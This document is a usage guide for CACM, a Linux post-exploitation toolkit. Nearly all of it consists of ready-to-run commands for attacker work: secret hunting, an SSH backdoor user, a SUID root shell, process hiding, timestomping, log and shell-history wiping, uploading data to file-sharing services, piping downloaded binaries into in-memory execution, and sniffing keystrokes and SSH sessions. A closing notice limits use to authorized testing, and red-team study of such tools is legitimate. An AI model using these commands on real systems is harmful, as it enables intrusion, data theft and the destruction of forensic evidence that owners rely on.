# CACM Tool Usage Guide

> Generated from real command implementations under `commands/` in the current source tree.
> Project: https://github.com/RuoJi6/CACM

---

## 📖 Introduction

**CACM (Come and catch me)** is a Go-based **Linux post-exploitation / persistence / anti-forensics** toolkit. The current version (`v1.0`) ships **37** command modules covering:

- Reconnaissance (port scan, sub-domain enum, secret hunting, EDR/AV detection, Java/Docker info)
- Network stealth (ghost IP, port multiplexing, TCP forward, covert download/upload)
- Remote access & transfer (stealth SSH/SCP)
- Privilege escalation & persistence (SUID shell, SSH backdoor user, silent user switch)
- Stealth & anti-forensics (process hiding, hidden HOME / tmux, timestomp, log cleaning, secure delete)
- Data collection (process I/O sniffing, SSH session sniffing)
- Execution (in-memory binary execution)

Highlights:

- Single static Go binary, easy to upload to a target
- Built-in i18n (Chinese/English via build tag), explicit ATT&CK mapping
- Interactive shell **and** single-command modes
- Embedded compressed resources (fingerprints/config) – UPX-friendly

---

## 🚀 Quick Start

```bash
# 1. Interactive shell (recommended)
./CACM
CACM> xhelp     # list all available commands

# 2. Single command
./CACM -c "scan 192.168.1.0/24 -p 22,80,443"

# 3. Top-level help
./CACM -h
```

Common conventions:

- Every command supports `--help` / `-h`
- Many commands accept `-o <file>` to write output
- Network-fetching commands typically support `--unsafe` to skip SSL verification

---

## 🛠️ Commands by Category

### 1. Reconnaissance

#### `scan` – Port scan & fingerprinting (T1046)

```bash
scan 192.168.1.0/24 -p 22,80,443
scan example.com -p 1-65535 -t 4000
scan 10.0.0.1 --timeout 5000
```

#### `netspy` – ICMP/ARP host discovery (T1018)

```bash
netspy ping 192.168.1.1
netspy arp  192.168.1.0/24
netspy scan 10.0.0.0/24
```

#### `dns` – Concurrent DNS A resolution (T1590.005)

```bash
dns google.com github.com baidu.com
```

#### `rdns` – Reverse DNS via public databases (T1590.005)

```bash
rdns 8.8.8.8 1.1.1.1
```

#### `sub` – Sub-domain enumeration via crt.sh / ip.thc.org (T1590.005)

```bash
sub example.com
```

#### `find_subdomains` – Extract sub-domains from local files (T1083)

```bash
find_subdomains target.com
find_subdomains target.com /var/log /tmp
```

#### `ws` – Server/host info collection (T1082)

```bash
ws https://example.com
ws 192.168.1.1:8080
```

#### `xpty` – Logged-in users / terminals (T1033)

```bash
xpty
```

#### `wfind` – Find writable directories (T1083)

```bash
wfind /var/www
wfind /tmp /var/tmp /home
```

#### `np` – Secret scanner with CN-friendly patterns (T1552.001)

```bash
np /tmp
np /home/user --force
np /var/www -o secrets.txt
```

#### `searchall` – Filesystem-wide secret hunt (T1552.001)

```bash
searchall /home
searchall / --workers 8 --env
searchall /var/www --custom-regex "password.*=.*" -o leak.txt
```

#### `lpe` – Run linPEAS / winPEAS in-memory (T1068)

```bash
lpe
lpe --download-only
lpe -u https://custom/linpeas.sh --unsafe --timeout=30
```

#### `edr` – Detect EDR/AV/firewall (T1518.001)

```bash
edr scan
edr scan -v
edr check -o edr_result.txt
```

#### `jarspy` – Java process / JAR analysis (T1592.002)

```bash
jarspy --list
jarspy --list -o /tmp/jars
jarspy --jps
jarspy --heapdump heap.hprof
jarspy --decompile
```

#### `xdocker` – Docker container discovery & extraction (T1613)

```bash
xdocker list
xdocker images
xdocker search password
xdocker extract <container_id> /etc/passwd
```

---

### 2. Network Stealth

#### `xghostip` – Ghost / virtual source IP (T1090.003, root)

```bash
GHOST_IP=192.168.1.100 xghostip start
xghostip stop
```

| Env var | Purpose |
|---|---|
| `GHOST_IP` / `GHOST_IP_WAN` / `GHOST_IP_LAN` | Spoofed IP |
| `GHOST_NAME` | Process name disguise |
| `GHOST_IPT` | iptables binary path |

#### `xbounce` – TCP forward proxy (T1090.001)

```bash
xbounce 8888 192.168.1.100 22
xbounce list
xbounce stop 8888
```

#### `portmux` – Port multiplexing (T1090.001)

```bash
portmux setup 80 192.168.1.100 4444 "USER-AGENT: backdoor"
portmux activate 80 "trigger_pattern"
portmux status
portmux cleanup
```

#### `dl` – Multi-method download (T1071.001)

```bash
dl https://example.com/f.zip
dl https://raw.githubusercontent.com/... -g
dl https://example.com/x.sh --unsafe -o x.sh
dl https://example.com/f --method=python
```

#### `transfer` – Upload to file-sharing services (T1041)

```bash
transfer /tmp/data.tar.gz
transfer /var/www --name exfil.tar
transfer /tmp/secret.txt --provider bashupload --unsafe
```

---

### 3. Remote Access

#### `xssh` – Stealth SSH (T1021.004)

Skips `known_hosts`, uses ControlMaster connection multiplexing, minimizes auth-log footprint.

```bash
xssh user@example.com
xssh root@10.0.0.1 'whoami; id'
xssh -p 2222 admin@target.com
```

#### `xscp` – Stealth SCP (T1021.004)

```bash
xscp /tmp/file user@10.0.0.1:/tmp/
xscp user@remote:/etc/passwd /tmp/passwd
```

---

### 4. Privilege Escalation

#### `xsu` – Silent user switch (T1134.001, root)

No wtmp/utmp/lastlog footprint.

```bash
xsu root
xsu mysql /bin/bash
xsu nobody whoami
```

#### `suidshell` – SUID shell backdoor (T1548.001, root)

```bash
suidshell create
suidshell create --path=/tmp/.sx --immutable
suidshell create --path=/tmp/.sx --reference=/bin/ls --no-time
suidshell delete --path=/tmp/.sx
```

#### `lpe`

See Reconnaissance.

---

### 5. Persistence

#### `ssh_backdoor` – SSH backdoor user lifecycle (T1136.001, root)

```bash
ssh_backdoor add backup pass123
ssh_backdoor key backup "ssh-rsa AAAAB3NzaC..."
ssh_backdoor hide backup
ssh_backdoor protect
ssh_backdoor list
ssh_backdoor remove backup
ssh_backdoor service start
```

---

### 6. Stealth & Anti-Forensics

#### `hide` – Process hiding via /proc bind mount (T1055, root)

```bash
hide 12345
hide list
hide unhide 12345
hide unhide 11,22,33
hide unhide-all
hide cleanup
```

#### `xhome` – Hidden temporary HOME (T1564.001)

```bash
xhome create
xhome create --path=/tmp/.workspace
xhome status
xhome cd
xhome destroy
```

#### `xtmux` – Hidden tmux sessions (T1564.001)

```bash
xtmux new-session -d -s hidden
xtmux attach -t hidden
xtmux list-sessions
```

#### `ctime` – Sync ctime to mtime (T1070.006, root)

```bash
ctime /tmp/a.txt
ctime /tmp/a.txt /tmp/b.txt
```

#### `notime` – Run command at reference file's timestamp (T1070.006, root)

```bash
notime /etc/passwd touch /tmp/newfile
notime /usr/bin/bash cp /tmp/x /usr/bin/
```

#### `notime_cp` – Copy preserving all timestamps (T1070.006)

```bash
notime_cp /etc/passwd /tmp/passwd.bak
notime_cp /original/dir /new/dir
```

#### `shred` – Overwrite & delete (T1070.004)

```bash
shred /tmp/x.log
shred /tmp/a /tmp/b /tmp/c
```

#### `xlog` – Strip lines from logs / clear journal (T1070.003, root)

```bash
xlog "admin login"  /var/log/auth.log
xlog "curl"         /home/user/.bash_history
xlog --journal --since="2024-01-01"
```

#### `historydel` – Shell history cleanup (T1070.003)

```bash
historydel list
historydel search "curl" root
historydel delrange 10 20
historydel clear
```

---

### 7. Execution

#### `memexec` – In-memory binary execution (T1055)

```bash
memexec /tmp/payload arg1 arg2
memexec https://example.com/elf
curl -s https://example.com/elf | memexec
```

---

### 8. Data Collection & Monitoring

#### `tit` – Process stdin/stdout sniffing (T1056.001, root)

```bash
tit list
tit 12345 30
tit 12345 60 --debug
```

#### `sshmon` – SSH session / network sniffing (T1040)

```bash
sshmon start
sshmon start --size=100 --encrypt --stealth
sshmon logs --tail=50
sshmon status
sshmon stop
sshmon clean
```

---

## 🔧 Environment Variables

```bash
export HS_TOKEN="your_secret_key_here"           # AES-256-GCM key
export CACM_HOME="/tmp/.cacm_workspace"          # Working directory
export GHOST_IP=192.168.1.100                    # Ghost source IP
export GHOST_NAME=kworker/u2:1                   # Process-name disguise
```

---

## 🔐 Privilege Requirements

| Level | Commands |
|---|---|
| Must run as root | `ctime` `notime` `xghostip` `hide` `xlog` `portmux` `xbounce` `ssh_backdoor` `suidshell` `tit` `xsu` |
| Docker group or root | `xdocker` |
| Unprivileged OK | All others |

---

## ⚠️ Legal Notice

- For **authorized** penetration testing & security research **only**
- Obtain **written authorization** before engaging any target
- Comply with all applicable laws and regulations
- The authors and maintainers accept **no liability** for misuse

---

## 🔗 Links

- Project: https://github.com/RuoJi6/CACM
- Reference table: [CACM Tools Reference Table](./CACM-工具速查表---CACM-Tools-Reference-Table)
- 中文手册: [CACM 工具使用教程](./CACM-工具使用教程)

---
*CACM (Come and catch me) – Linux Post-Exploitation / Persistence / Anti-Forensics Toolkit v1.0*
